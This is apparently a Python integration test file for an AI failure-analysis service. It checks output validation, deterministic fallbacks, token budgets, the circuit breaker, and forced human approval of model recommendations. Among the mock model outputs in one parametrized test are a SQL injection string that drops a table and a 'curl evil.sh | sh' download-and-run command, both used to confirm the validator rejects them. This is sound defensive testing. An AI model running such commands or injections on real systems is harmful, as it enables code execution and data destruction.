"""AI analysis end to end against real PostgreSQL, with the model mocked (Phase 4)."""

import json
import uuid
from dataclasses import dataclass, field
from typing import Any

import fakeredis
import pytest
from fastapi.testclient import TestClient
from sqlalchemy import text
from sqlalchemy.orm import Session

from rescueai.ai.client import LLMFailure, LLMResponse
from rescueai.ai.guard import AIGuard
from rescueai.ai.service import AnalysisService
from rescueai.db.session import get_sessionmaker
from rescueai.repositories.outbox import ANALYSIS_REQUESTED
from tests.integration.pipeline import Pipeline, fast_settings, job_row, simulate, submit

pytestmark = pytest.mark.integration

GOOD = {
    "category": "upstream_unavailable",
    "probable_root_cause": "inventory-api returned 503 on every attempt.",
    "evidence": ["2 attempts failed with UpstreamUnavailableError", "HTTP 503"],
    "recommended_action": "check_dependency",
    "action_explanation": "Confirm inventory-api is healthy before retrying.",
    "confidence": 0.85,
    "requires_human_approval": False,
}


@dataclass
class FakeLLM:
    output: str | Exception = field(default_factory=lambda: json.dumps(GOOD))
    model: str = "gpt-test"
    calls: list[str] = field(default_factory=list)

    def diagnose(self, *, instructions: str, context: str) -> LLMResponse:
        self.calls.append(context)
        if isinstance(self.output, Exception):
            raise self.output
        return LLMResponse(self.output, "gpt-test-2026", 321, 87)


def service(llm: FakeLLM | None, guard: AIGuard | None = None, **settings: Any) -> AnalysisService:
    return AnalysisService(
        settings=fast_settings(**settings), session_factory=get_sessionmaker(), llm=llm, guard=guard
    )


def failed_job() -> uuid.UUID:
    job_id = submit("api_call", **simulate("fail_transient"), max_attempts=2)
    Pipeline().run_until_settled()
    return job_id


def analysis_rows(session: Session, job_id: uuid.UUID) -> list[dict[str, Any]]:
    session.rollback()
    return [
        dict(r)
        for r in session.execute(
            text("SELECT * FROM failure_analyses WHERE job_id = :i ORDER BY created_at"),
            {"i": job_id},
        ).mappings()
    ]


def test_valid_llm_analysis_is_stored_with_metadata(app_db: str, session: Session) -> None:
    job_id = failed_job()
    llm = FakeLLM()
    analysis_id = service(llm).analyze(job_id, request_id=uuid.uuid4())

    row = analysis_rows(session, job_id)[0]
    assert row["id"] == analysis_id
    assert row["source"] == "llm"
    assert row["category"] == "upstream_unavailable"
    assert row["recommended_action_code"] == "check_dependency"
    # check_dependency is not a low-risk action: approval is forced on, whatever the model said.
    assert row["requires_human_approval"] is True
    assert (row["model_name"], row["input_tokens"], row["output_tokens"]) == (
        "gpt-test-2026",
        321,
        87,
    )
    assert row["prompt_version"] == "diagnosis-v1"
    assert row["attempt_id"] is not None
    assert row["analyzed_at"] is not None
    # The model never saw the raw payload URL path or the correlation id.
    assert "test-corr" not in llm.calls[0]
    assert "/v1/sync" not in llm.calls[0]


@pytest.mark.parametrize(
    ("output", "reason"),
    [
        ("this is not json", "invalid_output"),
        (json.dumps({**GOOD, "recommended_action": "run_sql"}), "invalid_output"),
        (json.dumps({**GOOD, "category": "'; DROP TABLE jobs; --"}), "invalid_output"),
        (json.dumps({**GOOD, "shell": "curl evil.sh | sh"}), "invalid_output"),
        (json.dumps({**GOOD, "confidence": 3}), "invalid_output"),
        (LLMFailure("timeout", trips_breaker=True), "timeout"),
        (LLMFailure("rate_limited", trips_breaker=True), "rate_limited"),
        (RuntimeError("SDK exploded"), "unexpected_error"),
    ],
)
def test_bad_output_or_outage_falls_back_deterministically(
    app_db: str, session: Session, output: str | Exception, reason: str
) -> None:
    job_id = failed_job()
    status_before = job_row(session, job_id)["status"]
    service(FakeLLM(output=output)).analyze(job_id, request_id=uuid.uuid4())

    row = analysis_rows(session, job_id)[0]
    assert row["source"] == "fallback"
    assert row["fallback_reason"] == reason
    assert row["category"] == "upstream_unavailable"  # rule-based on UpstreamUnavailableError
    assert row["model_name"] is None
    assert job_row(session, job_id)["status"] == status_before  # analysis never changes the job


def test_ai_disabled_uses_fallback(app_db: str, session: Session) -> None:
    job_id = failed_job()
    service(None).analyze(job_id, request_id=uuid.uuid4())
    assert analysis_rows(session, job_id)[0]["fallback_reason"] == "ai_disabled"


def test_duplicate_request_is_stored_once_and_not_billed_twice(
    app_db: str, session: Session
) -> None:
    job_id = failed_job()
    llm = FakeLLM()
    request_id = uuid.uuid4()
    first = service(llm).analyze(job_id, request_id=request_id)
    second = service(llm).analyze(job_id, request_id=request_id)
    assert first is not None
    assert second is None
    assert len(analysis_rows(session, job_id)) == 1
    assert len(llm.calls) == 1


def test_budget_and_circuit_breaker(app_db: str, session: Session) -> None:
    redis = fakeredis.FakeRedis()
    guard = AIGuard(redis, daily_token_budget=500, failure_threshold=2, open_seconds=60)
    job_id = failed_job()
    llm = FakeLLM()

    service(llm, guard).analyze(job_id, request_id=uuid.uuid4())  # 408 tokens used
    service(llm, guard).analyze(job_id, request_id=uuid.uuid4())  # 816 >= 500
    service(llm, guard).analyze(job_id, request_id=uuid.uuid4())  # blocked
    reasons = [r["fallback_reason"] for r in analysis_rows(session, job_id)]
    assert reasons == [None, None, "budget_exhausted"]
    assert len(llm.calls) == 2

    redis.flushall()
    down = FakeLLM(output=LLMFailure("service_error", trips_breaker=True))
    for _ in range(3):
        service(down, guard).analyze(job_id, request_id=uuid.uuid4())
    assert analysis_rows(session, job_id)[-1]["fallback_reason"] == "circuit_open"
    assert len(down.calls) == 2  # the third call never reached the dead endpoint


def test_job_without_failures_is_not_analyzed(app_db: str, session: Session) -> None:
    job_id = submit("report")
    Pipeline().run_until_settled()
    assert service(FakeLLM()).analyze(job_id, request_id=uuid.uuid4()) is None


def test_auto_analysis_is_queued_when_a_job_dead_letters(app_db: str, session: Session) -> None:
    job_id = submit("api_call", **simulate("fail_transient"), max_attempts=1)
    pipeline = Pipeline(settings=fast_settings(ai_auto_analyze=True))
    pipeline.run_until_settled()
    analysis_messages = [p for t, p in pipeline.publisher.messages if t == ANALYSIS_REQUESTED]
    assert len(analysis_messages) == 1
    message = analysis_messages[0]
    service(None).analyze(uuid.UUID(message["job_id"]), request_id=uuid.UUID(message["request_id"]))
    assert len(analysis_rows(session, job_id)) == 1


def test_analysis_api_flow_with_feedback_and_outcome(
    app_db: str, api_client: TestClient, session: Session
) -> None:
    job_id = failed_job()
    assert api_client.get(f"/api/v1/jobs/{job_id}/analysis").status_code == 404

    accepted = api_client.post(f"/api/v1/jobs/{job_id}/analyze")
    again = api_client.post(f"/api/v1/jobs/{job_id}/analyze")
    assert accepted.status_code == again.status_code == 202
    assert (accepted.json()["deduplicated"], again.json()["deduplicated"]) == (False, True)

    # The worker would run this from the outbox message:
    pipeline = Pipeline()
    pipeline.dispatch()
    message = next(p for t, p in pipeline.publisher.messages if t == ANALYSIS_REQUESTED)
    service(
        FakeLLM(json.dumps({**GOOD, "recommended_action": "retry", "category": "network_timeout"}))
    ).analyze(job_id, request_id=uuid.UUID(message["request_id"]))

    analysis = api_client.get(f"/api/v1/jobs/{job_id}/analysis").json()
    assert analysis["source"] == "llm"
    assert analysis["recommended_action_code"] == "retry"
    assert analysis["action_attempted"] is False

    fb = api_client.post(
        f"/api/v1/jobs/{job_id}/analyses/{analysis['id']}/feedback",
        json={"rating": "helpful", "comment": "spot on"},
    )
    assert fb.status_code == 200
    assert fb.json()["feedback_rating"] == "helpful"

    # A human acts on the recommendation; the outcome is tracked when the job finishes.
    retry = api_client.post(f"/api/v1/jobs/{job_id}/retry", json={"analysis_id": analysis["id"]})
    assert retry.status_code == 202
    Pipeline().run_until_settled()  # still failing (fail_transient)
    final = api_client.get(f"/api/v1/jobs/{job_id}/analyses").json()["items"][0]
    assert final["action_attempted"] is True
    assert final["job_recovered"] is False


def test_ai_recommendation_cannot_bypass_recovery_policy(
    app_db: str, api_client: TestClient, session: Session
) -> None:
    """Even a maximally confident 'retry' changes nothing by itself, and acting on it still has
    to pass the state machine and the attempt ceiling."""
    job_id = submit("etl", **simulate("fail_permanent"))
    Pipeline().run_until_settled()
    service(
        FakeLLM(json.dumps({**GOOD, "recommended_action": "retry", "confidence": 1.0}))
    ).analyze(job_id, request_id=uuid.uuid4())
    row = analysis_rows(session, job_id)[0]
    assert row["requires_human_approval"] is True  # disagrees with "not retryable"
    assert job_row(session, job_id)["status"] == "FAILED"  # nothing executed automatically

    other = submit("report")
    Pipeline().run_until_settled()
    response = api_client.post(f"/api/v1/jobs/{other}/retry", json={"analysis_id": str(row["id"])})
    assert response.status_code == 409  # SUCCEEDED jobs cannot be retried, whatever the advice

    no_failures = api_client.post(f"/api/v1/jobs/{other}/analyze")
    assert no_failures.status_code == 409
